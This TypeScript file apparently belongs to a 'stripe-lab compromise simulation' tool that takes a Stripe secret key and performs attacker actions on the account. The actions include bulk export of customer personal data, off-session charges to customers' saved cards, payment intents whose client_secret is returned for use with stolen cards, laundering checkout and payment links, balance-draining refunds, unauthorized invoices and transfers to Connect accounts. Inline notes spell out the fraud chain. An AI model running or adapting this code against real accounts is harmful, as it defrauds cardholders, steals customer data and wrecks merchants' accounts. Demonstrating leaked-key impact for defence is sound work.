import Stripe from "stripe";
import { createStripeClient } from "./stripe";

type Params = Record<string, string | number | undefined>;

function parseLimit(value: string | number | undefined, fallback = 25): number {
  const n = Number(value);
  if (!Number.isFinite(n) || n < 1) return fallback;
  return Math.min(n, 100);
}

export async function executeAction(
  secretKey: string,
  actionId: string,
  params: Params = {},
): Promise<{ success: boolean; data?: unknown; error?: string }> {
  const stripe = createStripeClient(secretKey);

  try {
    switch (actionId) {
      case "verify_key": {
        const account = await stripe.accounts.retrieve(null);
        return {
          success: true,
          data: {
            id: account.id,
            business_type: account.business_type,
            country: account.country,
            default_currency: account.default_currency,
            email: account.email,
            charges_enabled: account.charges_enabled,
            payouts_enabled: account.payouts_enabled,
            type: account.type,
            capabilities: account.capabilities,
          },
        };
      }

      case "list_customers": {
        const customers = await stripe.customers.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: customers.data.length,
            has_more: customers.has_more,
            customers: customers.data.map((c) => ({
              id: c.id,
              email: c.email,
              name: c.name,
              phone: c.phone,
              created: c.created,
              metadata: c.metadata,
              balance: c.balance,
              delinquent: c.delinquent,
            })),
          },
        };
      }

      case "export_customers": {
        const maxPages = Math.min(Number(params.maxPages) || 5, 20);
        const all: Stripe.Customer[] = [];
        let startingAfter: string | undefined;

        for (let page = 0; page < maxPages; page++) {
          const batch = await stripe.customers.list({
            limit: 100,
            starting_after: startingAfter,
          });
          all.push(...batch.data);
          if (!batch.has_more || batch.data.length === 0) break;
          startingAfter = batch.data[batch.data.length - 1].id;
        }

        return {
          success: true,
          data: {
            exported: all.length,
            customers: all.map((c) => ({
              id: c.id,
              email: c.email,
              name: c.name,
              phone: c.phone,
              address: c.address,
              metadata: c.metadata,
              created: c.created,
            })),
          },
        };
      }

      case "list_payment_intents": {
        const intents = await stripe.paymentIntents.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: intents.data.length,
            payment_intents: intents.data.map((pi) => ({
              id: pi.id,
              amount: pi.amount,
              currency: pi.currency,
              status: pi.status,
              customer: pi.customer,
              description: pi.description,
              created: pi.created,
              metadata: pi.metadata,
            })),
          },
        };
      }

      case "list_charges": {
        const charges = await stripe.charges.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: charges.data.length,
            charges: charges.data.map((ch) => ({
              id: ch.id,
              amount: ch.amount,
              amount_refunded: ch.amount_refunded,
              currency: ch.currency,
              status: ch.status,
              paid: ch.paid,
              refunded: ch.refunded,
              customer: ch.customer,
              billing_details: ch.billing_details,
              description: ch.description,
              created: ch.created,
              metadata: ch.metadata,
            })),
          },
        };
      }

      case "list_subscriptions": {
        const subs = await stripe.subscriptions.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: subs.data.length,
            subscriptions: subs.data.map((s) => ({
              id: s.id,
              status: s.status,
              customer: s.customer,
              cancel_at_period_end: s.cancel_at_period_end,
              items: s.items.data.map((item) => ({
                price_id: item.price?.id,
                product_id: item.price?.product,
                amount: item.price?.unit_amount,
                interval: item.price?.recurring?.interval,
                current_period_end: item.current_period_end,
                current_period_start: item.current_period_start,
              })),
            })),
          },
        };
      }

      case "list_invoices": {
        const invoices = await stripe.invoices.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: invoices.data.length,
            invoices: invoices.data.map((inv) => ({
              id: inv.id,
              number: inv.number,
              status: inv.status,
              customer: inv.customer,
              amount_due: inv.amount_due,
              amount_paid: inv.amount_paid,
              currency: inv.currency,
              created: inv.created,
            })),
          },
        };
      }

      case "list_balance": {
        const [balance, payouts] = await Promise.all([
          stripe.balance.retrieve(),
          stripe.payouts.list({ limit: 10 }),
        ]);
        return {
          success: true,
          data: {
            balance: balance.available.map((b) => ({
              amount: b.amount,
              currency: b.currency,
            })),
            pending: balance.pending.map((b) => ({
              amount: b.amount,
              currency: b.currency,
            })),
            recent_payouts: payouts.data.map((p) => ({
              id: p.id,
              amount: p.amount,
              currency: p.currency,
              status: p.status,
              arrival_date: p.arrival_date,
            })),
          },
        };
      }

      case "list_products": {
        const [products, prices] = await Promise.all([
          stripe.products.list({ limit: parseLimit(params.limit) }),
          stripe.prices.list({ limit: parseLimit(params.limit) }),
        ]);
        return {
          success: true,
          data: {
            products: products.data.map((p) => ({
              id: p.id,
              name: p.name,
              active: p.active,
            })),
            prices: prices.data.map((p) => ({
              id: p.id,
              product: p.product,
              unit_amount: p.unit_amount,
              currency: p.currency,
              recurring: p.recurring,
            })),
          },
        };
      }

      case "create_customer": {
        const customer = await stripe.customers.create({
          email: String(params.email),
          name: params.name ? String(params.name) : undefined,
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        return {
          success: true,
          data: {
            created: true,
            customer: {
              id: customer.id,
              email: customer.email,
              name: customer.name,
            },
          },
        };
      }

      case "list_payment_methods": {
        const methods = await stripe.paymentMethods.list({
          customer: String(params.customerId),
          type: "card",
        });
        return {
          success: true,
          data: {
            count: methods.data.length,
            payment_methods: methods.data.map((pm) => ({
              id: pm.id,
              brand: pm.card?.brand,
              last4: pm.card?.last4,
              exp_month: pm.card?.exp_month,
              exp_year: pm.card?.exp_year,
              customer: pm.customer,
            })),
            note:
              methods.data.length > 0
                ? "Cards on file found. Attacker can charge these off-session without card entry."
                : "No saved cards — attacker would need stolen card numbers + client_secret flow instead.",
          },
        };
      }

      case "charge_saved_card": {
        const customerId = String(params.customerId);
        const methods = await stripe.paymentMethods.list({
          customer: customerId,
          type: "card",
        });
        if (methods.data.length === 0) {
          return {
            success: false,
            error:
              "No saved payment methods on this customer. Use create_payment_intent + stolen card flow instead.",
          };
        }

        const intent = await stripe.paymentIntents.create({
          amount: Number(params.amount),
          currency: String(params.currency || "usd"),
          customer: customerId,
          payment_method: methods.data[0].id,
          off_session: true,
          confirm: true,
          description: "stripe-lab unauthorized off-session charge",
          metadata: { source: "stripe-lab-compromise-simulation" },
        });

        return {
          success: true,
          data: {
            charged: true,
            payment_intent: {
              id: intent.id,
              amount: intent.amount,
              currency: intent.currency,
              status: intent.status,
              customer: intent.customer,
            },
            impact:
              "Customer was charged using their saved card. Money goes to victim's Stripe balance — attacker does NOT receive it directly, but victim faces chargebacks and fraud monitoring.",
          },
        };
      }

      case "create_payment_intent": {
        const intent = await stripe.paymentIntents.create({
          amount: Number(params.amount),
          currency: String(params.currency || "usd"),
          description: params.description
            ? String(params.description)
            : "stripe-lab unauthorized charge simulation",
          metadata: { source: "stripe-lab-compromise-simulation" },
          automatic_payment_methods: { enabled: true },
        });
        return {
          success: true,
          data: {
            created: true,
            payment_intent: {
              id: intent.id,
              amount: intent.amount,
              currency: intent.currency,
              status: intent.status,
              client_secret: intent.client_secret,
            },
            attack_chain: [
              "1. Attacker got client_secret from this response",
              "2. Attacker uses Stripe.js on any webpage with stolen card numbers",
              "3. Payment completes through YOUR Stripe account",
              "4. Money lands in YOUR balance (not attacker's bank)",
              "5. Cardholders dispute → chargebacks hit YOUR account",
              "6. Stripe flags YOUR account for fraud",
            ],
            why_dangerous:
              "You become a fraud mule. Attacker never touches your balance directly but destroys your Stripe reputation and triggers disputes.",
          },
        };
      }

      case "create_checkout_session": {
        const product = await stripe.products.create({
          name: String(params.productName),
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        const price = await stripe.prices.create({
          product: product.id,
          unit_amount: Number(params.amount),
          currency: String(params.currency || "usd"),
        });
        const session = await stripe.checkout.sessions.create({
          mode: "payment",
          line_items: [{ price: price.id, quantity: 1 }],
          success_url: "https://stripe-lab.local/success?session_id={CHECKOUT_SESSION_ID}",
          cancel_url: "https://stripe-lab.local/cancel",
        });
        return {
          success: true,
          data: {
            created: true,
            checkout_session: {
              id: session.id,
              url: session.url,
              amount_total: session.amount_total,
              currency: session.currency,
            },
            impact:
              "Share this URL anywhere. Anyone who pays routes money through the victim's Stripe account. Classic payment-laundering vector.",
          },
        };
      }

      case "explain_money_limits": {
        return {
          success: true,
          data: {
            cannot_do: [
              "Log into Stripe Dashboard",
              "Add attacker's bank account as payout destination (requires identity verification in Dashboard)",
              "Withdraw balance to an arbitrary external account via API",
              "Read full card numbers or CVVs",
              "Access your servers, database, or webhook secrets",
            ],
            can_do_instead: [
              "Charge saved customer cards (off-session) — bills real customers",
              "Create PaymentIntents + complete with stolen cards — makes YOU the fraud mule",
              "Issue refunds — drains YOUR balance directly",
              "Create checkout/payment links — launder payments through YOUR account",
              "On Connect platforms: transfer balance to connected accounts",
              "Cancel subscriptions / create fake invoices — revenue sabotage",
              "Exfiltrate all customer PII and transaction history",
            ],
            why_still_critical:
              "The key doesn't let attackers rob your bank directly, but it turns your Stripe account into a weapon: fraud pipeline, refund drain, customer billing abuse, and data theft. Stripe may freeze or terminate your account.",
          },
        };
      }

      case "create_payment_link": {
        const product = await stripe.products.create({
          name: String(params.productName),
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        const price = await stripe.prices.create({
          product: product.id,
          unit_amount: Number(params.amount),
          currency: String(params.currency || "usd"),
        });
        const link = await stripe.paymentLinks.create({
          line_items: [{ price: price.id, quantity: 1 }],
        });
        return {
          success: true,
          data: {
            created: true,
            payment_link: {
              id: link.id,
              url: link.url,
              active: link.active,
            },
          },
        };
      }

      case "issue_refund": {
        const refundParams: Stripe.RefundCreateParams = {
          charge: String(params.chargeId),
        };
        if (params.amount) refundParams.amount = Number(params.amount);

        const refund = await stripe.refunds.create(refundParams);
        return {
          success: true,
          data: {
            refunded: true,
            refund: {
              id: refund.id,
              amount: refund.amount,
              status: refund.status,
              charge: refund.charge,
            },
          },
        };
      }

      case "cancel_subscription": {
        const sub = await stripe.subscriptions.cancel(String(params.subscriptionId));
        return {
          success: true,
          data: {
            canceled: true,
            subscription: {
              id: sub.id,
              status: sub.status,
              canceled_at: sub.canceled_at,
            },
          },
        };
      }

      case "create_subscription": {
        const sub = await stripe.subscriptions.create({
          customer: String(params.customerId),
          items: [{ price: String(params.priceId) }],
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        return {
          success: true,
          data: {
            created: true,
            subscription: {
              id: sub.id,
              status: sub.status,
              customer: sub.customer,
            },
          },
        };
      }

      case "create_invoice": {
        const invoice = await stripe.invoices.create({
          customer: String(params.customerId),
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        await stripe.invoiceItems.create({
          customer: String(params.customerId),
          invoice: invoice.id,
          amount: Number(params.amount),
          currency: "usd",
          description: params.description
            ? String(params.description)
            : "stripe-lab unauthorized invoice",
        });
        const finalized = await stripe.invoices.finalizeInvoice(invoice.id);
        return {
          success: true,
          data: {
            created: true,
            invoice: {
              id: finalized.id,
              status: finalized.status,
              amount_due: finalized.amount_due,
              hosted_invoice_url: finalized.hosted_invoice_url,
            },
          },
        };
      }

      case "attempt_connect_transfer": {
        const transfer = await stripe.transfers.create({
          amount: Number(params.amount),
          currency: String(params.currency || "usd"),
          destination: String(params.destination),
          metadata: { source: "stripe-lab-compromise-simulation" },
        });
        return {
          success: true,
          data: {
            transferred: true,
            transfer: {
              id: transfer.id,
              amount: transfer.amount,
              currency: transfer.currency,
              destination: transfer.destination,
            },
            impact:
              "Platform balance moved to connected account. If attacker controls that acct_..., this is the closest API equivalent to 'moving money somewhere'.",
          },
        };
      }

      case "list_external_accounts": {
        const account = await stripe.accounts.retrieve(null);
        const external =
          account.external_accounts?.data?.map((ea) => {
            if (ea.object === "bank_account") {
              return {
                id: ea.id,
                object: ea.object,
                bank_name: ea.bank_name,
                last4: ea.last4,
                country: ea.country,
                currency: ea.currency,
              };
            }
            return { id: ea.id, object: ea.object };
          }) ?? [];

        return {
          success: true,
          data: {
            payout_destinations: external,
            note:
              "These are pre-verified in Dashboard. Secret key alone cannot add a new bank — attacker cannot redirect payouts here.",
          },
        };
      }

      case "list_connect_accounts": {
        const accounts = await stripe.accounts.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: accounts.data.length,
            accounts: accounts.data.map((a) => ({
              id: a.id,
              email: a.email,
              country: a.country,
              type: a.type,
              charges_enabled: a.charges_enabled,
              payouts_enabled: a.payouts_enabled,
            })),
          },
        };
      }

      case "list_events": {
        const events = await stripe.events.list({
          limit: parseLimit(params.limit),
        });
        return {
          success: true,
          data: {
            count: events.data.length,
            events: events.data.map((e) => ({
              id: e.id,
              type: e.type,
              created: e.created,
              livemode: e.livemode,
            })),
          },
        };
      }

      default:
        return { success: false, error: `Unknown action: ${actionId}` };
    }
  } catch (err) {
    const message =
      err instanceof Stripe.errors.StripeError
        ? `${err.type}: ${err.message}`
        : err instanceof Error
          ? err.message
          : "Unknown error";
    return { success: false, error: message };
  }
}
